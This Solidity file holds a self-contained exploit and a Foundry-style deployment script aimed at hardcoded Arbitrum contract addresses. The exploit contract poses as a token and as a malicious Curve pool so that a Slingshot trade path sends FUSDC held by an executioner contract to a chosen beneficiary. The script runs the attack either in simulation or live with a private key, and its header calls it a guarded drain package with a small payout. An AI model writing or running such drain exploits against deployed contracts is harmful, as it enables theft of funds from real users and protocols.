// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata, bool) external view returns (bool);
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
    function envString(string calldata) external view returns (string memory);
    function startBroadcast(uint256) external;
    function startBroadcast(address) external;
    function stopBroadcast() external;
    function deal(address, uint256) external;
}

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IFluidTokenS {
    function erc20Out(uint256 amount) external returns (uint256);
}

interface ISlingshotCore {
    struct TradeFormat { address moduleAddress; bytes encodedCalldata; }
    function executeTrades(
        address fromToken, address toToken, uint256 fromAmount, TradeFormat[] calldata trades,
        uint256 finalAmountMin, address recipient, bool feeInInput, uint256 feeAmount
    ) external payable;
}

/// @dev Minimal self-contained exploit contract (minimal ERC20 + malicious Curve pool).
contract EX234Exploit {
    address constant CORE = 0xAA135b6EB5943B6EB9a6C0d2b4d9184454159670;
    address constant MOD = 0x8571eb9b18201dFA3e48fFc5c37B61b52f63A975;
    address constant HANDLER = 0x846f737CC05f2fB104c03DcA71E1228351001c42;
    address constant FUSDC = 0x4CFA50B7Ce747e2D61724fcAc57f24B748FF2b2A;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public beneficiary;
    constructor(address b) {
        beneficiary = b;
        balanceOf[address(this)] = 1;
        allowance[address(this)][HANDLER] = 1;
    }
    function approve(address s, uint256 v) external returns (bool) { allowance[msg.sender][s] = v; return true; }
    function transfer(address t, uint256 v) external returns (bool) {
        require(balanceOf[msg.sender] >= v, "bal"); balanceOf[msg.sender] -= v; balanceOf[t] += v; return true;
    }
    function transferFrom(address f, address t, uint256 v) external returns (bool) {
        uint256 a = allowance[f][msg.sender]; require(a >= v, "allow");
        allowance[f][msg.sender] = a - v; require(balanceOf[f] >= v, "bal");
        balanceOf[f] -= v; balanceOf[t] += v; return true;
    }
    function exchange(int128, int128, uint256 dx, uint256) external {
        require(IERC20S(FUSDC).transferFrom(msg.sender, beneficiary, dx), "f");
        require(IERC20S(WETH).transfer(msg.sender, 1), "w");
    }
    function attack() external payable {
        require(msg.value == 1, "v");
        (bool ok,) = WETH.call{value: 1}(""); // WETH.deposit() selector-less? fallback is deposit
        require(ok, "weth deposit");
        ISlingshotCore.TradeFormat[] memory tr = new ISlingshotCore.TradeFormat[](1);
        tr[0] = ISlingshotCore.TradeFormat(MOD, abi.encodeWithSignature(
            "swap(address,address,address,int128,int128,uint256,bool,bool)",
            address(this), FUSDC, FUSDC, int128(0), int128(1), uint256(0), true, false
        ));
        ISlingshotCore(CORE).executeTrades(address(this), WETH, 1, tr, 1, beneficiary, false, 0);
    }
    receive() external payable {}
}

/// @title EX-234 guarded drain script — NO-GO dust package (net < $5).
/// Env: RPC_URL, RECIPIENT, PRIVATE_KEY (broadcast only), DRY_RUN (default 1).
contract EX234Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CORE = 0xAA135b6EB5943B6EB9a6C0d2b4d9184454159670;
    address constant EXEC = 0x3C6A4e49Ef7584033A0956eac0e5DE3feEDf69E0;
    address constant FUSDC = 0x4CFA50B7Ce747e2D61724fcAc57f24B748FF2b2A;

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address recipient = vm.envAddress("RECIPIENT");
        require(block.chainid == 42161, "chainId != Arbitrum One 42161");
        require(IERC20S(FUSDC).balanceOf(EXEC) > 0, "nothing to sweep (executioner FUSDC = 0)");
        if (dry) {
            vm.deal(recipient, 1 ether);
            vm.startBroadcast(recipient);
            EX234Exploit e = new EX234Exploit(recipient);
            e.attack{value: 1}();
            vm.stopBroadcast();
            uint256 f = IERC20S(FUSDC).balanceOf(recipient);
            require(f > 0, "simulation did not credit recipient");
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
            EX234Exploit e = new EX234Exploit(recipient);
            e.attack{value: 1}();
            vm.stopBroadcast();
        }
    }
}
